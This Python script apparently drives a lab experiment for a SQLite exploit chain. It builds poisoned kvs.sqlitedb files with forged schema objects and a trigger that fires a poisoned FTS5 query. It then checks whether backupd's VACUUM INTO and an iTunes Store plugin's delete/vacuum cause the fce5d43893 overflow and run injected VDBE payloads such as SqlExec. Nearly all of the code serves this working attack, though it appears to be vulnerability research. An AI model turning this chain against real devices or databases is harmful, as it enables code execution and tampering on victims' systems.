#!/usr/bin/env python3
"""exp_kvs.py - kvs-reopen-lab experiments (lab only, Linux x86_64, SQLite 3.54.0).

Question: after a successful VACUUM INTO (backupd compaction of kvs.sqlitedb),
does the produced copy keep the forged schema, and does the plugin's second SQL
("delete from kvs_value where domain not in (...); vacuum;" on a READWRITE
connection, agents/backupd-flow-static/RAPPORT.md §7) trigger the fce5d43893
overflow + payload again?

Cases (each builds a fresh poisoned base with gen_kvs.py):
  trap_view      fce5-aop montage: view pwn placeholder + forged table pwn AS SELECT
                 (trap). Payload halt.
  fresh          forged table pwn AS SELECT without placeholder view (control).
  none           no forged object at all (negative control). Payload halt.
  trig_halt      forged TRIGGER on kvs_value (body = the poisoned SELECT) ;
                 payload OP_Halt.
  trig_result    same trigger ; payload Integer(0x1337)+ResultRow+Halt (the result
                 row is read by FTS5 as iPg -> trg_out shows 127 instead of 381).
  trig_sql_sel   same trigger ; payload OP_SqlExec("SELECT 1") + Halt.
  trig_sql_ins   same trigger ; payload OP_SqlExec("INSERT INTO trg_out VALUES(7)") + Halt.
  trig_sql_cre   same trigger ; payload OP_SqlExec("CREATE TABLE zz(a)") + Halt.
  repeat_trig    trig_halt x N ; repeat_none  none x N.

Traces: sim_kvs is built with dbg_patch.py (NB_DBG=1 -> NBREADY/NBEXEC) and
fts5-filter/xz_sim.c (XZOVERFLOW ... beyond_block=901 when the 901-byte payload
is written past pBuf into the 1024-byte XZone neighbour).

Usage: python3 exp_kvs.py [all|trap|trig|rep|case_name ...]
"""
import hashlib
import os
import re
import shutil
import struct
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_kvs, gen_pw, mkprog  # noqa: E402

WORK = os.environ.get('WORK', '/tmp/kvs-reopen-lab')
SIM = os.path.join(WORK, 'sim_kvs')
LOGS = os.path.join(HERE, 'logs')
PLUGIN_SQL = ("delete from kvs_value where domain not in ('com.apple.itunesstored', "
              "'com.apple.mobile.iTunes.store'); vacuum;")
TRIG = ("CREATE TRIGGER trg_del AFTER DELETE ON kvs_value BEGIN "
        "INSERT INTO trg_out SELECT count(*) FROM n CROSS JOIN ty('a*') AS y "
        "CROSS JOIN tx('c0 : a') AS x; END")

OPS = {
    'halt': lambda pa: [mkprog.op('Halt')],
    'result': lambda pa: [mkprog.op('Integer', p1=0x1337, p2=1),
                         mkprog.op('ResultRow', p1=1, p2=1),
                         mkprog.op('Halt')],
    'sql': lambda pa: [mkprog.op('SqlExec', p1=1, p4type=mkprog.P4_STATIC, p4=pa['leaf']),
                       mkprog.op('Halt')],
}


def sym(name):
    out = subprocess.run(['nm', SIM], capture_output=True, text=True).stdout
    for l in out.splitlines():
        p = l.split()
        if len(p) == 3 and p[2] == name:
            return int(p[0], 16)
    raise SystemExit('%s not found in %s' % (name, SIM))


def run_sim(args, errfile, env_extra=None):
    env = dict(os.environ, NB_DBG='1')
    if env_extra:
        env.update(env_extra)
    with open(errfile, 'w') as ef:
        return subprocess.run([SIM] + args, stdout=subprocess.PIPE, stderr=ef,
                              text=True, env=env, timeout=300)


def trace_stats(errfile):
    """Parse the NB_DBG trace: histogram of xop0 opcodes of the nOp=18 Vdbe
    (`ty_idx`), overflow count (beyond_block=901), total NBEXEC."""
    hist = {}
    nbexec = 0
    over901 = 0
    with open(errfile, errors='replace') as f:
        prev = None
        for line in f:
            if line.startswith('NBEXEC'):
                nbexec += 1
                prev = line
            elif line.startswith('  xop0') and prev is not None and 'nOp=18' in prev:
                m = re.search(r'op=(\d+)', line)
                if m:
                    op = int(m.group(1))
                    hist[op] = hist.get(op, 0) + 1
                prev = line if line.startswith('NBEXEC') else None
            if 'beyond_block=901' in line:
                over901 += 1
    corr = {k: v for k, v in hist.items() if k != 8}
    return {'nbexec': nbexec, 'hist18': hist, 'corr': corr, 'over901': over901}


def schema_rows(path):
    p = subprocess.run([SIM, 'schema', path], capture_output=True, text=True, timeout=60)
    rows = []
    for l in p.stdout.splitlines():
        if not l.startswith('SCHEMA '):
            continue
        m = re.match(r'SCHEMA rowid_row type=(\S+) name=(\S*) tbl=(\S*) root=(-?\d+) sqllen=(-?\d+) sql=(.*)$', l)
        if m:
            rows.append({'type': m.group(1), 'name': m.group(2), 'tbl': m.group(3),
                         'root': int(m.group(4)), 'sqllen': int(m.group(5)), 'sql': m.group(6)})
    return rows


def data_digest(path, table):
    import sqlite3
    c = sqlite3.connect(path)
    rows = c.execute('select id, block from %s order by id' % table).fetchall()
    c.close()
    h = hashlib.sha256()
    for _, b in rows:
        h.update(bytes(b))
    return len(rows), h.hexdigest()[:16]


def read_copy_db(path):
    """Inspect the copy with python sqlite3 (its own SQLite, 3.45): returns
    (ok, err_or_dict)."""
    import sqlite3
    try:
        c = sqlite3.connect(path)
        d = {}
        d['kvs'] = c.execute('select domain,key from kvs_value order by key').fetchall()
        d['trg_out'] = c.execute('select * from trg_out').fetchall()
        d['schema'] = c.execute("select type,name,rootpage,substr(sql,1,200) from sqlite_schema order by rowid").fetchall()
        c.close()
        return True, d
    except Exception as e:  # malformed schema etc.
        return False, '%s: %s' % (type(e).__name__, e)


def build_base(name, payload, trap, trigger_sql=None):
    db = os.path.join(WORK, name + '.db')
    gen_kvs.build(db, payload, 42, 1016, trap=trap, trigger_sql=trigger_sql)
    return db


def case(name, trap, payload_ops, sqlstr=None, trigger_sql=None,
         expect=None, save_schema=False):
    """Run first VACUUM INTO (sim_kvs run, READONLY) then the plugin SQL on the
    copy (sim_kvs reopen, READWRITE, single sqlite3_exec).  Returns a dict."""
    pa = {'leaf': sym('xz_fake_leaf')}
    ops = OPS[payload_ops](pa)
    pay = mkprog.make_payload(ops)
    okfr, _, _ = mkprog.check_framing(pay)
    db = build_base(name, pay, trap, trigger_sql=trigger_sql)
    outdb = os.path.join(WORK, 'o' + name + '.db')
    envx = {}
    if sqlstr is not None:
        open(os.path.join(WORK, 'sql.bin'), 'wb').write(sqlstr.encode() + b'\x00')
        envx['XZ_FAKE_FILE'] = os.path.join(WORK, 'sql.bin')
    p1 = run_sim(['run', db, outdb], os.path.join(WORK, name + '.err'), envx)
    st1 = trace_stats(os.path.join(WORK, name + '.err'))
    res = {'name': name, 'framing': okfr, 'run_rc': p1.returncode,
           'run_out': p1.stdout.strip(), 'st1': st1, 'copy': os.path.exists(outdb)}
    if not res['copy']:
        res['schema_copy'] = []
        res['reopen_rc'] = None
        res['st2'] = None
        res['db2'] = (False, 'no copy')
    else:
        rows = schema_rows(outdb)
        res['schema_copy'] = rows
        if save_schema:
            with open(os.path.join(LOGS, name + '_copy_schema.txt'), 'w') as f:
                for r in rows:
                    f.write('%-7s %-12s tbl=%-10s root=%d sqllen=%d sql=%s\n' %
                            (r['type'], r['name'], r['tbl'], r['root'], r['sqllen'], r['sql']))
        # copy of the copy, reopened READWRITE exactly like MBiTunesStorePlugin
        rw = os.path.join(WORK, 'r' + name + '.db')
        shutil.copy(outdb, rw)
        if os.path.exists(os.path.join(WORK, 'r' + name + '.err')):
            os.remove(os.path.join(WORK, 'r' + name + '.err'))
        envr = dict(envx)
        p2 = run_sim(['reopen', rw, PLUGIN_SQL], os.path.join(WORK, 'r' + name + '.err'), envr)
        res['reopen_rc'] = p2.returncode
        res['reopen_out'] = p2.stdout.strip()
        m = re.search(r'rc=(-?\d+) extended=', p2.stdout)
        res['reopen_sql_rc'] = int(m.group(1)) if m else None
        res['st2'] = trace_stats(os.path.join(WORK, 'r' + name + '.err'))
        ok, d = read_copy_db(rw)
        res['db2'] = (ok, d)
        res['rw'] = rw
        if save_schema:
            if ok:
                with open(os.path.join(LOGS, name + '_after_r2_schema.txt'), 'w') as f:
                    for r in d['schema']:
                        f.write('%s\n' % (r,))
    # save compact trace extract
    with open(os.path.join(LOGS, name + '_trace.txt'), 'w') as f:
        for tag, st in (('first', res['st1']), ('reopen', res['st2'])):
            if st:
                f.write('%s: nbexec=%d hist18=%s corr=%s over901=%d\n' %
                        (tag, st['nbexec'], st['hist18'], st['corr'], st['over901']))
        f.write('copy schema objects: %s\n' % [(r['type'], r['name'], r['root']) for r in res['schema_copy']])
        f.write('reopen: rc=%s %s\n' % (res['reopen_rc'], res.get('reopen_out', '')))
        ok, d = res['db2']
        if ok:
            f.write('kvs_value=%s\n' % (d['kvs'],))
            f.write('trg_out=%s\n' % (d['trg_out'],))
        else:
            f.write('copy inspect: %s\n' % d)
    # expectations
    checks = []
    if expect:
        for k, v in expect.items():
            checks.append((k, v(res)))
    res['checks'] = checks
    res['pass'] = all(ok for _, ok in checks)
    # report
    print('== %-14s framing=%s run_rc=%d copy=%s' % (name, okfr, res['run_rc'], res['copy']))
    print('   first : %s' % res['run_out'][:150])
    print('   traces:  first hist18=%s over901=%d | reopen hist18=%s over901=%d' %
          (res['st1']['hist18'], res['st1']['over901'],
           (res['st2'] or {}).get('hist18'), (res['st2'] or {}).get('over901', 0)))
    if res['schema_copy']:
        forged = [r for r in res['schema_copy'] if r['name'] in ('pwn', 'trg_del')]
        print('   copy schema (pwn/trg): %s' % [(r['type'], r['name'], r['root'], r['sql'][:70]) for r in forged])
        print('   copy schema objs: %d rows' % len(res['schema_copy']))
    if res['reopen_rc'] is not None:
        print('   reopen: %s' % (res['reopen_out'].splitlines() or [''])[-1][:220])
        ok, d = res['db2']
        if ok:
            print('   copy kvs_value=%s trg_out=%s' % (d['kvs'], d['trg_out']))
        else:
            print('   copy inspect: %s' % d)
    for k, okc in checks:
        print('   check %-28s %s' % (k, 'PASS' if okc else 'FAIL'))
    return res


# ---------------------------------------------------------------- expectations
def has_corr(res, op):
    return res['st2'] is not None and op in res['st2']['corr'] and res['st2']['corr'][op] >= 1


def no_corr(res):
    return res['st2'] is not None and res['st2']['corr'] == {}


def copy_schema_malformed(res):
    ok, d = res['db2']
    return (not ok) and ('malformed database schema' in d)


def trg_out_is(res, vals):
    ok, d = res['db2']
    return ok and d['trg_out'] == vals


def kvs_kept(res):
    ok, d = res['db2']
    return ok and d['kvs'] == [('com.apple.itunesstored', 'k1'), ('com.apple.mobile.iTunes.store', 'k2')]


def main(argv):
    os.makedirs(LOGS, exist_ok=True)
    what = argv[1:] or ['all']
    if not os.path.exists(SIM):
        subprocess.run(['sh', os.path.join(HERE, 'build.sh')], check=True,
                       env=dict(os.environ, WORK=WORK))
    results = []
    do_all = 'all' in what

    def want(k):
        return do_all or k in what

    if want('trap'):
        r = case('trap_view', 'view', 'halt', expect={
            'run_rc=0': lambda r: r['run_rc'] == 0,
            'first payload exec (op 71)': lambda r: r['st1']['corr'].get(71, 0) >= 1,
            'first over901>=1': lambda r: r['st1']['over901'] >= 1,
            'copy has materialized pwn': lambda r: any(
                x['type'] == 'table' and x['name'] == 'pwn' and x['sql'].startswith('CREATE TABLE pwn("count(*)"')
                for x in r['schema_copy']),
            'copy has view pwn (duplicate)': lambda r: any(
                x['type'] == 'view' and x['name'] == 'pwn' for x in r['schema_copy']),
            'copy: no forged AS SELECT row': lambda r: not any(
                'AS SELECT' in x['sql'] and x['type'] == 'table' for x in r['schema_copy']),
            'reopen sqlite3_exec rc=11 malformed': lambda r: r['reopen_sql_rc'] == 11 and copy_schema_malformed(r),
            'reopen: no payload exec': no_corr,
        }, save_schema=True)
        results.append(r)
        r = case('fresh', 'fresh', 'halt', expect={
            'run_rc=11 (no copy)': lambda r: r['run_rc'] == 3 and not r['copy'],
        })
        results.append(r)
    if want('none'):
        r = case('none', 'none', 'halt', expect={
            'run_rc=0': lambda r: r['run_rc'] == 0,
            'first: no payload exec': lambda r: r['st1']['corr'] == {} and r['st1']['over901'] == 0,
            'reopen sqlite3_exec rc=0': lambda r: r['reopen_sql_rc'] == 0,
            'reopen: no payload exec': no_corr,
            'kvs_value cleaned (2 rows)': kvs_kept,
            'trg_out empty': lambda r: trg_out_is(r, []),
        })
        results.append(r)
    if want('trig'):
        trig = dict(trigger_sql=TRIG)
        base = dict(
            run_rc=0, first_noexec=1, reopen_rc=0, kvs=kvs_kept,
            copy_has_trigger=lambda r: any(x['type'] == 'trigger' and x['name'] == 'trg_del' for x in r['schema_copy']),
        )
        r = case('trig_halt', 'none', 'halt', expect={
            'run_rc=0': lambda r: r['run_rc'] == 0,
            'first: no payload exec (quiet)': lambda r: r['st1']['corr'] == {},
            'copy has trigger verbatim': base['copy_has_trigger'],
            'reopen sqlite3_exec rc=0': lambda r: r['reopen_sql_rc'] == 0,
            'R2 overflow over901>=1': lambda r: r['st2']['over901'] >= 1,
            'R2 payload exec (op 71)': lambda r: has_corr(r, 71),
            'R2 trg_out=(381,),(381,)': lambda r: trg_out_is(r, [(381,), (381,)]),
            'R2 kvs_value cleaned': kvs_kept,
        }, save_schema=True, **trig)
        # verify tx_data / ty_data copied byte-identical (source vs copy)
        d1 = data_digest(os.path.join(WORK, 'trig_halt.db'), 'tx_data')
        d2 = data_digest(os.path.join(WORK, 'otrig_halt.db'), 'tx_data')
        t1 = data_digest(os.path.join(WORK, 'trig_halt.db'), 'ty_data')
        t2 = data_digest(os.path.join(WORK, 'otrig_halt.db'), 'ty_data')
        r['checks'] += [('copy tx_data identical', d1 == d2), ('copy ty_data identical', t1 == t2)]
        r['pass'] = all(ok for _, ok in r['checks'])
        print('   check %-28s %s (%s vs %s)' % ('copy tx_data identical', 'PASS' if d1 == d2 else 'FAIL', d1, d2))
        print('   check %-28s %s' % ('copy ty_data identical', 'PASS' if t1 == t2 else 'FAIL'))
        results.append(r)

        r = case('trig_result', 'none', 'result', expect={
            'run_rc=0': lambda r: r['run_rc'] == 0,
            'first: no payload exec': lambda r: r['st1']['corr'] == {},
            'reopen sqlite3_exec rc=0': lambda r: r['reopen_sql_rc'] == 0,
            'R2 payload exec (op 72)': lambda r: has_corr(r, 72),
            'R2 trg_out=(127,),(0,)': lambda r: trg_out_is(r, [(127,), (0,)]),
        }, **trig)
        results.append(r)

        r = case('trig_sql_sel', 'none', 'sql', sqlstr='SELECT 1', expect={
            'run_rc=0': lambda r: r['run_rc'] == 0,
            'first: no payload exec': lambda r: r['st1']['corr'] == {},
            'reopen sqlite3_exec rc=0': lambda r: r['reopen_sql_rc'] == 0,
            'R2 payload exec (SqlExec 149)': lambda r: has_corr(r, 149),
            'R2 trg_out=(381,),(381,)': lambda r: trg_out_is(r, [(381,), (381,)]),
        }, **trig)
        results.append(r)

        r = case('trig_sql_ins', 'none', 'sql', sqlstr='INSERT INTO trg_out VALUES(7)', expect={
            'run_rc=0': lambda r: r['run_rc'] == 0,
            'first: no payload exec': lambda r: r['st1']['corr'] == {},
            'reopen sqlite3_exec rc=0': lambda r: r['reopen_sql_rc'] == 0,
            'R2 payload exec (SqlExec 149)': lambda r: has_corr(r, 149),
            'R2 row 7 written by SqlExec': lambda r: r['db2'][0] and (7,) in r['db2'][1]['trg_out'],
        }, **trig)
        results.append(r)

        r = case('trig_sql_cre', 'none', 'sql', sqlstr='CREATE TABLE zz(a)', expect={
            'run_rc=0': lambda r: r['run_rc'] == 0,
            'first: no payload exec': lambda r: r['st1']['corr'] == {},
            'reopen sqlite3_exec rc=1 SQL logic err': lambda r: r['reopen_sql_rc'] == 1,
            'R2 payload exec (SqlExec 149)': lambda r: has_corr(r, 149),
            'no zz table in copy': lambda r: r['db2'][0] and not any(x[1] == 'zz' for x in r['db2'][1]['schema']),
        }, **trig)
        results.append(r)
    if want('rep'):
        n = 8
        good = 0
        for i in range(n):
            r = case('rep_trig_%02d' % i, 'none', 'halt', trigger_sql=TRIG,
                     expect={'run_rc=0': lambda r: r['run_rc'] == 0,
                             'first quiet': lambda r: r['st1']['corr'] == {},
                             'reopen sqlite3_exec rc=0': lambda r: r['reopen_sql_rc'] == 0,
                             'R2 exec op71': lambda r: has_corr(r, 71),
                             'R2 trg_out': lambda r: trg_out_is(r, [(381,), (381,)])})
            good += 1 if r['pass'] else 0
            results.append(r)
        print('REPEAT trig_halt: %d/%d PASS' % (good, n))
        good = 0
        for i in range(n):
            r = case('rep_none_%02d' % i, 'none', 'halt',
                     expect={'run_rc=0': lambda r: r['run_rc'] == 0,
                             'first quiet': lambda r: r['st1']['corr'] == {},
                             'reopen sqlite3_exec rc=0': lambda r: r['reopen_sql_rc'] == 0,
                             'R2 no exec': no_corr})
            good += 1 if r['pass'] else 0
            results.append(r)
        print('REPEAT none: %d/%d PASS' % (good, n))
    ok = all(r['pass'] for r in results)
    with open(os.path.join(LOGS, 'summary.txt'), 'w') as f:
        for r in results:
            f.write('%-14s %s\n' % (r['name'], 'PASS' if r['pass'] else 'FAIL'))
            for k, c in r['checks']:
                f.write('    %-32s %s\n' % (k, 'PASS' if c else 'FAIL'))
    print('ALL %s (%d cases)' % ('PASS' if ok else 'FAIL', len(results)))
    return 0 if ok else 1


if __name__ == '__main__':
    sys.exit(main(sys.argv))
